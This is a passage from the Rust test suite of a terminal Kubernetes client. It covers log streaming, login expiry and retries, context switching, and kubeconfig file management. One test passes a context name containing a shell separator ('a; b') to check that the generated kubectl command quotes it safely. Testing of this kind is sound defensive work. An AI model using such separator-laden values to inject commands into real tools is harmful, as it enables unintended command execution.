        until(&mut all, |v| broke(v) && count(v, "after the break") == 2);
        assert_eq!(count(all.0.log.as_ref().unwrap(), "line"), 3);
    }

    #[test]
    fn only_when_every_followed_container_failed_did_the_read_fail() {
        let spec = |source, follow| LogSpec {
            namespace: "lab".into(),
            pod: "two".into(),
            container: "c".into(),
            previous: false,
            follow,
            since: None,
            tail: 1,
            source,
            run: None,
        };
        let specs = [spec(0, false), spec(1, true), spec(2, true)];
        let first = |specs: &[LogSpec], failed: &[usize]| {
            let one = |&i: &usize| {
                let text = i.to_string();
                let kind = k8s::ApiFailure::Unreachable;
                (i, (Failure { kind, text }, i == 1))
            };
            whole_failure(specs, failed.iter().map(one).collect()).map(|(f, r)| (f.text, r))
        };
        assert_eq!(first(&specs, &[2, 1]), Some(("1".into(), true)));
        assert_eq!(first(&specs, &[0, 1, 2]), Some(("1".into(), true)));
        assert_eq!(first(&specs, &[0, 2]), None);
        assert_eq!(first(&specs[..1], &[0]), Some(("0".into(), false)));
        assert_eq!(first(&specs, &[]), None);
    }

    #[test]
    fn a_login_that_ran_out_in_one_stream_is_asked_for_again() {
        let (url, _asked) = log_server(|_, stream| {
            let _ = write!(stream, "{LOG_OPEN}");
            let _ = stream.read(&mut [0]);
        });
        let (mut app, session, _rx) = all_logs(&url, &FOLLOWED);
        let lost = |id| {
            let kind = k8s::ApiFailure::LoginNeeded;
            let text = "no login".into();
            Msg::LogOver(id, 1, Box::new(Err(Failure { kind, text })))
        };
        let id = app.log.as_ref().unwrap().id;
        take_msg(&mut app, &session, lost(id - 1));
        assert!(!app.login_lost, "of an older read");
        take_msg(&mut app, &session, lost(id));
        assert!(app.login_lost);
    }

    // Each try of the kind by the timer runs the program and fails; whether it was the last.
    fn failed_tries(session: &Session, rx: &mpsc::Receiver<Msg>, open: &Path, n: u8) -> Vec<bool> {
        let tries = (0..n).map(|_| {
            login::tests::note_run(open);
            let (kind, namespace) = (KindId::Deployment, None);
            let request = KindRequest {
                id: 1,
                kind,
                namespace,
            };
            begin_kind(session, request);
            let end = Instant::now() + Duration::from_secs(5);
            let update = loop {
                let left = end.saturating_duration_since(Instant::now());
                if let Msg::Kind(_, update) = rx.recv_timeout(left).unwrap() {
                    break update;
                }
            };
            stop_kind(session);
            thread::sleep(Duration::from_millis(600));
            update.failure().is_some_and(Failure::waits_for_login)
        });
        tries.collect()
    }

    fn with_open_gate() -> (Session, mpsc::Receiver<Msg>, PathBuf) {
        let mut session = session();
        let (tx, rx) = mpsc::channel();
        session.tx = tx;
        let (gate, open) = login::tests::open_gate();
        Arc::get_mut(session.cluster.get_mut()).unwrap().login = Some(gate);
        (session, rx, open)
    }

    // Its watch ends at the first failure, and the timer starts another one.
    #[test]
    fn a_kind_that_is_tried_again_by_the_timer_does_not_run_the_program_without_an_end() {
        let (session, rx, open) = with_open_gate();
        let told = failed_tries(&session, &rx, &open, 5);
        assert_eq!(told, [false, false, false, false, true]);
    }

    #[test]
    fn a_new_login_or_context_forgets_the_failures_of_a_kind() {
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        for undo in [watch_again, |app: &mut App, s: &Session| {
            leave_context(app, s, "next")
        }] {
            let (session, rx, open) = with_open_gate();
            assert_eq!(failed_tries(&session, &rx, &open, 4), [false; 4]);
            undo(&mut app, &session);
            stop_watchers(&session);
            assert_eq!(failed_tries(&session, &rx, &open, 1), [false]);
        }
    }

    fn refusing_with_program(
        message: &'static str,
    ) -> (Session, mpsc::Receiver<Msg>, mpsc::Receiver<String>) {
        let (url, asked) = log_server(move |_, stream| {
            let body = format!(
                r#"{{"kind":"Status","apiVersion":"v1","status":"Failure","message":"{message}","reason":"Unauthorized","code":401}}"#
            );
            let _ = write!(
                stream,
                "HTTP/1.1 401 Unauthorized\r\nconnection: close\r\ncontent-length: {}\r\n\r\n{body}",
                body.len()
            );
        });
        let mut session = session();
        let (tx, rx) = mpsc::channel();
        session.tx = tx;
        let client = {
            let _guard = session.runtime.enter();
            kube::Client::try_from(kube::Config::new(url.parse().unwrap())).unwrap()
        };
        let mut user: kube::config::AuthInfo =
            k8s_openapi::serde_json::from_str(r#"{"exec":{"command":"false"}}"#).unwrap();
        let mut to = cluster(&session, false);
        (to.client, to.watch_client) = (client.clone(), client);
        to.login = login::without_terminal(&mut user).unwrap().map(Arc::new);
        assert!(to.login.is_some());
        session.cluster.replace(Arc::new(to));
        (session, rx, asked)
    }

    #[test]
    fn every_watch_but_the_nodes_stays_in_the_fallback_namespace() {
        let (session, _rx, asked) = refusing_with_program("Unauthorized");
        start_watchers(&session, Some("shop"));
        let wait = Duration::from_secs(5);
        let mut paths: Vec<String> = (0..6)
            .map(|_| asked.recv_timeout(wait).unwrap())
            .map(|line| line.split([' ', '?']).nth(1).unwrap().to_owned())
            .collect();
        paths.sort();
        assert_eq!(
            paths,
            [
                "/api/v1/namespaces/shop/events",
                "/api/v1/namespaces/shop/events",
                "/api/v1/namespaces/shop/pods",
                "/api/v1/nodes",
                "/apis/autoscaling/v2/namespaces/shop/horizontalpodautoscalers",
                "/apis/batch/v1/namespaces/shop/jobs",
            ]
        );
    }

    #[test]
    fn r_on_the_denied_nodes_reads_them_again_once() {
        let (session, _rx, asked) = refusing_with_program("Unauthorized");
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        app.overview = Some(loaded_in("shop").overview);
        app.tab = app::Tab::Nodes;
        let press_r = |app: &mut App| handle_key(app, KeyEvent::from(KeyCode::Char('r')));
        press_r(&mut app);
        start_requests(&mut app, &session);
        assert!(
            session.watch_tasks.borrow().is_empty(),
            "nothing was denied"
        );
        app.nodes_error = Some(Failure {
            kind: k8s::ApiFailure::Denied,
            text: "no".into(),
        });
        press_r(&mut app);
        start_requests(&mut app, &session);
        let wait = Duration::from_secs(5);
        let mut paths = (0..6).map(|_| asked.recv_timeout(wait).unwrap());
        assert!(paths.any(|p| p.contains("/api/v1/nodes")));
        session.watch_tasks.borrow_mut().clear();
        start_requests(&mut app, &session);
        assert!(session.watch_tasks.borrow().is_empty(), "asked for once");
    }

    // The login is not over, so no run of the program would show these requests.
    #[test]
    fn a_watch_whose_login_is_refused_asks_once_and_not_again_by_itself() {
        let (session, rx, asked) = refusing_with_program("Unauthorized");
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        start_watchers(&session, None);
        thread::sleep(Duration::from_secs(3));
        assert_eq!(asked.try_iter().count(), 6, "one for each watch");
        for msg in rx.try_iter() {
            take_msg(&mut app, &session, msg);
        }
        assert!(app.login_lost);
        let kind = app.pods_error.map(|f| f.kind);
        assert_eq!(kind, Some(k8s::ApiFailure::LoginRefused));
    }

    // The app and its session after the one log it follows was refused with `message`.
    fn refused_log(message: &'static str) -> (App, Session) {
        let (session, rx, _asked) = refusing_with_program(message);
        let (mut app, ..) = all_logs("http://127.0.0.1:1", &FOLLOWED[1..2]);
        let id = app.log.as_ref().unwrap().id;
        let spec = LogSpec {
            namespace: "lab".into(),
            pod: "web".into(),
            container: "web".into(),
            previous: false,
            follow: true,
            since: None,
            tail: 1,
            source: 0,
            run: None,
        };
        let others = Vec::new();
        begin_log(&session, LogRequest { id, spec, others });
        for _ in 0..2 {
            let msg = rx.recv_timeout(Duration::from_secs(5)).unwrap();
            assert!(matches!(msg, Msg::LogOver(..) | Msg::LogEnd(..)));
            take_msg(&mut app, &session, msg);
        }
        (app, session)
    }

    #[test]
    fn a_log_whose_login_is_refused_ends_in_the_notice_and_is_read_again_after_r() {
        let (mut app, session) = refused_log("Unauthorized");
        assert!(app.login_lost && app.log_request.is_none());
        let old = app.log.as_ref().unwrap().id;
        handle_key(&mut app, KeyEvent::from(KeyCode::Char('r')));
        assert!(app.login_request);
        take_msg(&mut app, &session, Msg::LoginOpened(0));
        let asked = app.log_request.as_ref().map(|r| r.id);
        assert_eq!(asked, app.log.as_ref().map(|v| v.id));
        assert!(asked > Some(old));
    }

    #[test]
    fn a_log_with_lines_keeps_them_after_a_new_login_and_an_open_list_closes() {
        let (mut app, session) = refused_log("Unauthorized");
        app.log.as_mut().unwrap().picker = Some(2);
        take_msg(&mut app, &session, Msg::LoginOpened(0));
        assert_eq!(app.log.as_ref().unwrap().picker, None);
        let (mut app, session) = refused_log("Unauthorized");
        let view = app.log.as_mut().unwrap();
        let failure = match std::mem::replace(&mut view.state, app::LogState::Reading) {
            app::LogState::Failed(failure) => failure,
            _ => panic!("no line was read"),
        };
        let mut lines = LogBuffer::default();
        lines.push("kept");
        (view.state, view.refused) = (app::LogState::Ready(lines), Some(failure));
        take_msg(&mut app, &session, Msg::LoginOpened(0));
        assert!(app.log_request.is_none(), "r reads it again");
        assert!(app.log.as_ref().unwrap().has_lines());
    }

    // The API server passes on what the kubelet of the node answered.
    #[test]
    fn a_log_that_only_its_node_refuses_does_not_lose_the_login() {
        let (app, _session) = refused_log(
            "the server has asked for the client to provide credentials ( pods/log web)",
        );
        assert!(!app.login_lost);
        assert!(app.log.as_ref().unwrap().can_retry());
    }

    #[test]
    fn a_log_that_did_not_end_for_the_login_is_left_alone_by_a_new_one() {
        let (mut app, session, _rx) = all_logs("http://127.0.0.1:1", &FOLLOWED[1..2]);
        let id = app.log.as_ref().unwrap().id;
        app.login_lost = true;
        take_msg(&mut app, &session, Msg::LoginOpened(0));
        assert!(app.log_request.is_none() && app.log.as_ref().unwrap().id == id);
    }

    #[test]
    fn a_late_failure_does_not_undo_the_login_that_was_just_asked_for() {
        let (session, _rx, _asked) = refusing_with_program("Unauthorized");
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let refused = |epoch| {
            let (kind, text) = (k8s::ApiFailure::LoginRefused, String::new());
            Msg::Jobs(epoch, Box::new(KindUpdate::Failed(Failure { kind, text })))
        };
        app.login_lost = true;
        begin_login(&session);
        app.login_lost = false;
        take_msg(&mut app, &session, refused(0));
        assert!(!app.login_lost, "of the watches before r");
        take_msg(&mut app, &session, Msg::LoginOpened(0));
        take_msg(&mut app, &session, refused(0));
        assert!(app.login_lost, "of the new ones it counts");
        begin_login(&session);
        leave_context(&mut app, &session, "other");
        app.login_lost = false;
        take_msg(&mut app, &session, refused(1));
        assert!(app.login_lost, "nothing was asked for in this context");
    }

    // Its message would count as one of the new watches and close what `r` opened.
    #[test]
    fn a_new_login_waits_for_the_last_message_of_the_old_watches() {
        let (session, rx, open) = with_open_gate();
        let mut app = App::new(theme(Flavour::Mocha, true), "dev".into(), String::new());
        let (tx, (started, sends)) = (session.tx.clone(), mpsc::channel());
        let old = session.runtime.spawn(async move {
            tokio::task::block_in_place(|| {
                started.send(()).unwrap();
                std::thread::sleep(Duration::from_millis(200));
                let (kind, text) = (k8s::ApiFailure::LoginNeeded, String::new());
                let failed = KindUpdate::Failed(Failure { kind, text });
                tx.send(Msg::Jobs(0, Box::new(failed))).unwrap();
            });
        });
        session.watch_tasks.borrow_mut().push(old);
        sends.recv().unwrap();
        begin_login(&session);
        let mut seen = Vec::new();
        while seen.len() < 2 {
            let msg = rx.recv_timeout(Duration::from_secs(20)).unwrap();
            let is_opened = matches!(msg, Msg::LoginOpened(0));
            if is_opened || matches!(msg, Msg::Jobs(..)) {
                seen.push(is_opened);
                if !is_opened {
                    take_msg(&mut app, &session, msg);
                }
            }
        }
        assert_eq!(seen, [false, true], "opened before the old watch ended");
        assert!(!app.login_lost && open.exists());
    }

    #[test]
    fn a_container_that_ends_leaves_the_others_going_until_the_view_is_closed() {
        let (ended, one_ended) = mpsc::channel();
        let one_ended = Mutex::new(one_ended);
        let (gone, closed) = mpsc::channel();
        let all_asked = Barrier::new(3);
        let (url, _asked) = log_server(move |request, stream| {
            let _ = write!(stream, "{LOG_OPEN}{}", chunk("first\n"));
            all_asked.wait();
            if request.contains("container=web") {
                let _ = write!(stream, "{LOG_OVER}");
                let _ = ended.send(());
                return;
            }
            if request.contains("container=sidecar") {
                let _ = one_ended.lock().unwrap().recv();
                thread::sleep(Duration::from_millis(100));
                let _ = write!(stream, "{}", chunk("after the end\n"));
            }
            let _ = stream.read(&mut [0]);
            let _ = gone.send(());
        });
        let mut all = all_logs(&url, &["init setup run", "web run", "sidecar run"]);
        until(&mut all, |v| has_line(v, "after the end"));
        let (app, session, _) = &mut all;
        assert!(!app.log.as_ref().unwrap().ended);
        assert!(closed.try_recv().is_err());
        handle_key(app, KeyEvent::from(KeyCode::Esc));
        start_requests(app, session);
        for _ in 0..2 {
            closed.recv_timeout(Duration::from_secs(5)).expect("closed");
        }
    }

    #[test]
    fn a_context_switch_ends_the_view_of_all_containers_and_its_streams() {
        let (gone, closed) = mpsc::channel();
        let (url, asked) = log_server(move |_, stream| {
            let _ = write!(stream, "{LOG_OPEN}{}", chunk("line\n"));
            let _ = stream.read(&mut [0]);
            let _ = gone.send(());
        });
        let mut all = all_logs(&url, &FOLLOWED);
        assert!(all.0.log.as_ref().unwrap().all);
        until(&mut all, |v| has_line(v, "line"));
        let (app, session, _) = &mut all;
        for _ in 0..3 {
            asked
                .recv_timeout(Duration::from_secs(5))
                .expect("a request");
        }
        leave_context(app, session, "other");
        assert!(app.log.is_none());
        for _ in 0..3 {
            closed.recv_timeout(Duration::from_secs(5)).expect("closed");
        }
    }

    #[test]
    fn a_stuck_kubeconfig_read_leaves_q_and_ctrl_c_working() {
        let mut pending = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        handle_key(
            &mut pending,
            KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE),
        );
        assert!(pending.contexts_loading);
        let (tx, rx) = mpsc::channel();
        let (release, gate) = mpsc::channel::<()>();
        let mut asking = session();
        asking.tx = tx;
        read_contexts(&asking, move || {
            gate.recv().ok();
            let own = Ok((vec!["a".into()], Clashes::new()));
            (own, Default::default())
        });
        assert!(rx.try_recv().is_err());
        for msg in [
            key(KeyCode::Char('q'), KeyModifiers::NONE),
            key(KeyCode::Char('c'), KeyModifiers::CONTROL),
        ] {
            let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
            app.contexts_loading = true;
            apply_msg(&mut app, &session(), msg);
            assert!(app.quit);
        }
        release.send(()).unwrap();
        assert!(matches!(
            rx.recv_timeout(std::time::Duration::from_secs(5)),
            Ok(Msg::Contexts(Ok((names, _)), _)) if names == ["a"]
        ));
    }

    #[test]
    fn without_an_own_kubeconfig_added_files_are_enough() {
        let missing = || {
            let looked_in = String::new();
            Err(SetupError::NoKubeconfig {
                looked_in,
                added: Vec::new(),
            })
        };
        assert_eq!(own_contexts(missing(), true), Ok(Default::default()));
        let none = Err("no kubeconfig found".to_owned());
        assert_eq!(own_contexts(missing(), false), none);
        let broken = Err(SetupError::Other(anyhow::anyhow!("broken")));
        assert_eq!(own_contexts(broken, true), Err("broken".to_owned()));
    }

    // The user names a file there, so its absence is worth a line.
    #[test]
    fn a_kubeconfig_variable_that_leads_nowhere_is_an_error_also_with_added_files() {
        let (some, _) = listed(&["/c/a.yaml"]);
        let enough = |files: &[AddedContexts], value: Option<&str>| {
            added_are_enough(files, value.map(OsStr::new))
        };
        assert!(enough(&some, None) && enough(&some, Some("")));
        assert!(!enough(&some, Some("/typo.yaml")));
        let found = AddedContexts {
            path: "/h/.kube/eks".into(),
            names: Ok(vec!["dev".into()]),
            open_to_others: false,
            listed: None,
            found_too: false,
            is_dir: false,
        };
        let found = [found];
        assert!(enough(&found, None) && !enough(&found, Some("/typo.yaml")));
        assert!(!enough(&[], None));
    }

    #[test]
    fn the_read_result_opens_the_picker_only_when_one_was_asked_for_and_only_once() {
        let mut app = App::new(theme(Flavour::Mocha, true), "b".into(), String::new());
        let names = || {
            Msg::Contexts(
                Ok((vec!["a".into(), "b".into()], Clashes::new())),
                Default::default(),
            )
        };
        let session = session();
        *session.target.borrow_mut() = "b".into();
        apply_msg(&mut app, &session, names());
        assert!(app.contexts.is_none());
        app.contexts_loading = true;
        apply_msg(&mut app, &session, names());
        assert_eq!(app.contexts.as_ref().map(|p| p.at), Some(1));
        app.contexts.as_mut().unwrap().at = 0;
        apply_msg(&mut app, &session, names());
        assert_eq!(app.contexts.as_ref().map(|p| p.at), Some(0));
    }

    #[test]
    fn a_name_clash_follows_the_connected_context_and_leaving_it_clears_it() {
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        let session = session();
        let (clashing, plain) = (cluster(&session, true), cluster(&session, false));
        on_connected(&mut app, &session, Ok(clashing));
        assert!(app.name_clash);
        leave_context(&mut app, &session, "plain");
        assert!(!app.name_clash);
        app.name_clash = true;
        on_connected(&mut app, &session, Ok(plain));
        assert!(!app.name_clash);
    }

    fn dollar(app: &App) -> String {
        ui::command(app).to_string()
    }

    // As `connect` gives it.
    fn cluster_of(session: &Session, name: &str, off_current: bool) -> Cluster {
        Cluster {
            context: name.into(),
            off_current,
            ..cluster(session, false)
        }
    }

    #[test]
    fn a_command_names_the_context_from_a_switch_until_it_is_known_to_be_the_current_one() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "kind".into(), String::new());
        let restart = restart_web(1, Step::Cancel).op;
        let audited = |app: &App| ops_for(app, Step::Cancel).unwrap().0.told_command(&restart);
        assert_eq!(dollar(&app), "kubectl cluster-info");

        leave_context(&mut app, &session, "a; b");
        assert_eq!(dollar(&app), "kubectl --context 'a; b' cluster-info");
        on_connected(&mut app, &session, Ok(cluster_of(&session, "a; b", true)));
        assert_eq!(dollar(&app), "kubectl --context 'a; b' cluster-info");
        let told = "kubectl --context 'a; b' rollout restart deployment web -n lab";
        assert_eq!(audited(&app), told);

        leave_context(&mut app, &session, "kind");
        assert_eq!(dollar(&app), "kubectl --context kind cluster-info");
        on_connected(&mut app, &session, Ok(cluster_of(&session, "kind", false)));
        assert_eq!(dollar(&app), "kubectl cluster-info");
        let told = "kubectl rollout restart deployment web -n lab";
        assert_eq!(audited(&app), told);
    }

    #[test]
    fn a_failed_connection_after_a_switch_names_the_context() {
        let session = session();
        let mut app = App::new(theme(Flavour::Mocha, true), "kind".into(), String::new());
        leave_context(&mut app, &session, "dev");
        let failed = SetupError::Other(anyhow::anyhow!("refused"));
        on_connected(&mut app, &session, Err(failed));
        assert!(app.failure.is_some());
        assert_eq!(dollar(&app), "kubectl --context dev cluster-info");
    }

    #[test]
    fn p_writes_the_mark_off_the_loop_and_a_new_start_reads_it() {
        let dir = std::env::temp_dir().join(format!("k8rs-guard-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let file = MarksFile::new(dir.to_str(), None);
        let (tx, rx) = mpsc::channel();
        let mut session = session();
        session.marks = start_marks_worker(file.clone(), AddedFiles::new(None, None), tx);
        let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
        app.contexts_loading = true;
        let names = Ok((vec!["prod".into()], Clashes::new()));
        apply_msg(&mut app, &session, Msg::Contexts(names, Default::default()));
        let press = |app: &mut App, code| {
            apply_msg(app, &session, key(code, KeyModifiers::NONE));
        };
        let answer = |app: &mut App| {
            let msg = rx.recv_timeout(Duration::from_secs(5)).unwrap();
            apply_msg(app, &session, msg);
        };
        session.marks.send(MarkJob::Read).unwrap();
        press(&mut app, KeyCode::Char('p'));
        assert!(!app.marks.covers("prod"));
        answer(&mut app);
        answer(&mut app);
        assert!(app.marks.covers("prod") && file.read().covers("prod"));
        press(&mut app, KeyCode::Char('p'));
        for c in "prod".chars() {
            press(&mut app, KeyCode::Char(c));
        }
        press(&mut app, KeyCode::Enter);
        answer(&mut app);
        assert!(!app.marks.covers("prod") && !file.read().covers("prod"));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn a_mark_that_was_answered_is_not_waited_for_on_leaving() {
        let session = session();
        session.marks_pending.set(1);
        let mut app = App::new(theme(Flavour::Mocha, true), "prod".into(), String::new());
        let marks = Marks::default();
        apply_msg(&mut app, &session, Msg::MarkChanged(marks, None));
        assert_eq!(session.marks_pending.get(), 0);
    }

    #[test]
    fn leaving_waits_for_a_mark_being_written_but_not_for_ever() {
        let mark = |app: &mut App, session: &Session| {
            app.mark_request = Some(MarkRequest {
                context: "prod".into(),
                protect: true,
            });
            apply_key(
                app,
                session,
                KeyEvent::new(KeyCode::Char('q'), KeyModifiers::NONE),
            );
        };
        let mut app = App::new(theme(Flavour::Mocha, true), "".into(), String::new());
        let dir = std::env::temp_dir().join(format!("k8rs-leave-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let long = Duration::from_secs(5);
        for (xdg, saved) in [(dir.to_str(), true), (None, false)] {
            let (tx, rx) = mpsc::channel();
            let mut session = session();
            session.marks =
                start_marks_worker(MarksFile::new(xdg, None), AddedFiles::new(xdg, None), tx);
            mark(&mut app, &session);
            // Without a directory the file is unreadable.
            assert_eq!(finish_marks(&session, &rx, long).is_none(), saved);
            assert_eq!(session.marks_pending.get(), 0);
            assert_eq!(
                MarksFile::new(dir.to_str(), None).read().covers("prod"),
                saved
            );
            let _ = std::fs::remove_dir_all(&dir);
        }
        let (jobs, _stalled) = mpsc::channel();
        let (_tx, rx) = mpsc::channel();
        let mut session = session();
        session.marks = jobs;
        assert!(finish_marks(&session, &rx, long).is_none());
        mark(&mut app, &session);
        assert!(finish_marks(&session, &rx, Duration::from_millis(20)).is_some());
        session.tx = _tx;
        session
            .tx
            .send(Msg::MarkChanged(Marks::default(), Some("full".into())))
            .unwrap();
        assert_eq!(finish_marks(&session, &rx, long).as_deref(), Some("full"));
    }

    // With `/c/a.yaml` and `/c/b.yaml` in the list, and the picker on the first.
    struct Forgetting {
        dir: PathBuf,
        app: App,
        session: Session,
        rx: mpsc::Receiver<Msg>,
    }

    impl Forgetting {
        fn new(name: &str) -> Self {
            let dir =
                std::env::temp_dir().join(format!("k8rs-forget-{name}-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&dir);
            std::fs::create_dir_all(dir.join("k8rs")).unwrap();
            std::fs::write(dir.join("k8rs/kubeconfigs"), "/c/a.yaml\n/c/b.yaml\n").unwrap();
            let (tx, rx) = mpsc::channel();
            let mut session = session();
            let xdg = dir.to_str();
            let (marks, added) = (MarksFile::new(xdg, None), AddedFiles::new(xdg, None));
            session.marks = start_marks_worker(marks, added, tx.clone());
            session.tx = tx;
            let mut app = App::new(theme(Flavour::Mocha, true), "own".into(), String::new());
            open_contexts(
                &mut app,
                Ok(Default::default()),
                listed(&["/c/a.yaml", "/c/b.yaml"]),
                "",
            );
            Self {
                dir,
                app,
                session,
                rx,
            }
        }

        fn press(&mut self, code: KeyCode) {
            apply_key(&mut self.app, &self.session, KeyEvent::from(code));
        }

        fn answer(&self) -> Msg {
            self.rx.recv_timeout(Duration::from_secs(5)).unwrap()
        }

        fn list(&self) -> String {
            std::fs::read_to_string(self.dir.join("k8rs/kubeconfigs")).unwrap()
        }

        fn rows(&self) -> Vec<String> {
            let names = self.app.contexts.iter().flat_map(|p| &p.names);
            let file = |n: &crate::app::ContextName| n.id.file.clone();
            let files = names.filter_map(file);
            files.map(|f| f.display().to_string()).collect()
        }
    }

    impl Drop for Forgetting {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    fn listed(files: &[&str]) -> Listed {
        let file = |path: &&str| crate::k8s::AddedContexts {
            path: path.into(),
            names: Ok(vec!["dev".into()]),
            open_to_others: false,
            listed: Some(path.into()),
            found_too: false,
            is_dir: false,
        };
        (files.iter().map(file).collect(), None)
    }

    #[test]
    fn d_takes_the_file_off_the_list_and_the_open_picker_is_read_again() {
        let mut f = Forgetting::new("again");
        f.press(KeyCode::Char('D'));
        assert_eq!(f.session.marks_pending.get(), 1);
        let Msg::FilesChanged(marks, error) = f.answer() else {
            panic!("no FilesChanged");
        };
        assert_eq!((f.list().as_str(), &error), ("/c/b.yaml\n", &None));
        let read = || (Ok(Default::default()), listed(&["/c/b.yaml"]));
        on_files_changed(&mut f.app, &f.session, marks, error, read);
        assert_eq!(f.session.marks_pending.get(), 0);
        assert!(f.app.forgetting.is_none(), "`D` works again");
        let status = f.app.status.as_ref().expect("a status line");
        let told = "Forgot /c/a.yaml. The file is still there.";
        assert_eq!((status.mark, status.text.as_str()), (Some(Mark::Ok), told));
        let contexts = f.answer();
        apply_msg(&mut f.app, &f.session, contexts);
        assert_eq!(f.rows(), ["/c/b.yaml"]);
    }

    #[test]
    fn a_list_that_could_not_be_written_is_told_in_the_picker_and_not_as_done() {
        let mut f = Forgetting::new("failed");
        f.press(KeyCode::Char('D'));
        let _ = f.answer();
        let error = Some("full".to_owned());
        let read = || (Ok(Default::default()), listed(&["/c/a.yaml", "/c/b.yaml"]));
        on_files_changed(&mut f.app, &f.session, Marks::default(), error, read);
        assert_eq!(f.app.file_error.as_deref(), Some("full"));
        assert!(f.app.status.is_none() && f.app.forgetting.is_none());
    }

    #[test]
    fn a_closed_picker_is_not_read_again_and_stays_closed() {
        let mut f = Forgetting::new("closed");
        f.press(KeyCode::Char('D'));
        f.press(KeyCode::Esc);
        let _ = f.answer();
        let read = || panic!("read");
        on_files_changed(&mut f.app, &f.session, Marks::default(), None, read);
        assert!(f.app.status.is_some() && f.app.contexts.is_none());
        assert!(f.rx.recv_timeout(Duration::from_millis(100)).is_err());
        // The answer comes after `Esc`.
        let late = Msg::Contexts(Ok(Default::default()), listed(&["/c/b.yaml"]));
        apply_msg(&mut f.app, &f.session, late);
        assert!(f.app.contexts.is_none());
    }

    // `x` began to read the list before the file was taken off it.
    #[test]
    fn an_older_read_of_the_contexts_never_brings_the_file_back() {
        let mut f = Forgetting::new("older");
        let (release, gate) = mpsc::channel::<()>();
        f.app.contexts = None;
        f.app.contexts_loading = true;
        read_contexts(&f.session, move || {
            let _ = gate.recv();
            (Ok(Default::default()), listed(&["/c/a.yaml", "/c/b.yaml"]))
        });
        let read = || (Ok(Default::default()), listed(&["/c/b.yaml"]));
        on_files_changed(&mut f.app, &f.session, Marks::default(), None, read);
        let first =
            f.rx.recv_timeout(Duration::from_secs(1))
                .expect("the newer read");
        apply_msg(&mut f.app, &f.session, first);
        assert_eq!(f.rows(), ["/c/b.yaml"]);
        release.send(()).unwrap();
        if let Ok(older) = f.rx.recv_timeout(Duration::from_millis(200)) {
            apply_msg(&mut f.app, &f.session, older);
        }
        assert_eq!(f.rows(), ["/c/b.yaml"]);
    }

    #[test]
    fn leaving_waits_for_a_file_being_forgotten_and_no_longer() {
        let limit = Duration::from_secs(5);
        let mut f = Forgetting::new("leave");
        f.press(KeyCode::Char('D'));
        let start = Instant::now();
        assert_eq!(finish_marks(&f.session, &f.rx, limit), None);
        assert!(start.elapsed() < Duration::from_secs(1));
        assert_eq!(f.session.marks_pending.get(), 0);
        assert_eq!(f.list(), "/c/b.yaml\n");

        let mut f = Forgetting::new("leave-failed");
        std::fs::write(f.dir.join("k8rs/kubeconfigs"), b"\xff").unwrap();
        f.press(KeyCode::Char('D'));
        let told = finish_marks(&f.session, &f.rx, limit).expect("the reason");
        assert!(told.ends_with("), so nothing changed."), "{told}");
        assert_eq!(f.session.marks_pending.get(), 0);

        f.session.marks_pending.set(1);
        let told = finish_marks(&f.session, &f.rx, Duration::from_millis(20));
        let expected =
            "the last change to the protected contexts or the added files may not be saved";
        assert_eq!(told.as_deref(), Some(expected));
    }

    // The list and the exceptions of `Forgetting`, with a file that can be added.
    fn with_new_file(name: &str, users: &str) -> (Forgetting, PathBuf) {
        let mut f = Forgetting::new(name);
        let path = f.dir.join("new.yaml");
        let text = format!("contexts:\n- name: dev\n  context: {{cluster: c, user: u}}\n{users}");
        std::fs::write(&path, text).unwrap();
        f.press(KeyCode::Char('A'));
        handle_paste(&mut f.app, path.to_str().unwrap());
        (f, path)
    }

    fn take_answer(f: &mut Forgetting) {
        let msg = f.answer();
        apply_msg(&mut f.app, &f.session, msg);
    }

    fn refusal(f: &Forgetting) -> String {
        match f.app.add_file.as_ref().map(|add| &add.stage) {
            Some(crate::app::AddStage::Refused(why)) => why.clone(),
            other => panic!("not refused: {other:?}"),
        }
    }

    #[test]
    fn enter_adds_a_file_without_a_program_and_drops_its_old_exceptions() {
        let (mut f, path) = with_new_file("add", "");
        let exceptions = f.dir.join("k8rs/unprotected-contexts");
        let lines = format!("/c/a.yaml\tdev\n{}\tdev\n", path.display());
        std::fs::write(&exceptions, lines).unwrap();
        f.press(KeyCode::Enter);
        assert_eq!(f.list(), "/c/a.yaml\n/c/b.yaml\n");
        take_answer(&mut f);
        assert_eq!(f.session.marks_pending.get(), 1, "leaving waits for it");
        let Msg::FileAdded(added, marks, error) = f.answer() else {
            panic!("no FileAdded");
        };
        let read = || (Ok(Default::default()), listed(&["/c/a.yaml"]));
        let done = (added.as_path(), marks, error);
        on_file_added(&mut f.app, &f.session, done, read);
        assert_eq!(f.session.marks_pending.get(), 0);
        assert_eq!(
            f.list(),
            format!("/c/a.yaml\n/c/b.yaml\n{}\n", path.display())
        );
        let left = std::fs::read_to_string(&exceptions).unwrap();
        assert_eq!(left, "/c/a.yaml\tdev\n");
        assert!(f.app.add_file.is_none());
        take_answer(&mut f);
        assert_eq!(f.rows(), ["/c/a.yaml"], "the picker was read again");
    }

    #[test]
    fn a_directory_is_added_only_when_the_old_exceptions_under_it_are_gone() {
        for is_closed in [false, true] {
            let (mut f, _) = with_new_file("add-dir", "");
            let dir = f.dir.join("poc");
            std::fs::create_dir(&dir).unwrap();
            let context = "contexts:\n- name: dev\n  context: {cluster: c, user: u}\n";
            std::fs::write(dir.join("one"), context).unwrap();
            let exceptions = f.dir.join("k8rs/unprotected-contexts");
            let line = format!("{}/one\tdev\n", dir.display());
            match is_closed {
                true => std::fs::write(&exceptions, [line.as_bytes(), b"\xff"].concat()),
                false => std::fs::write(&exceptions, line),
            }
            .unwrap();
            f.app.add_file = Some(Default::default());
            crate::app::handle_paste(&mut f.app, dir.to_str().unwrap());
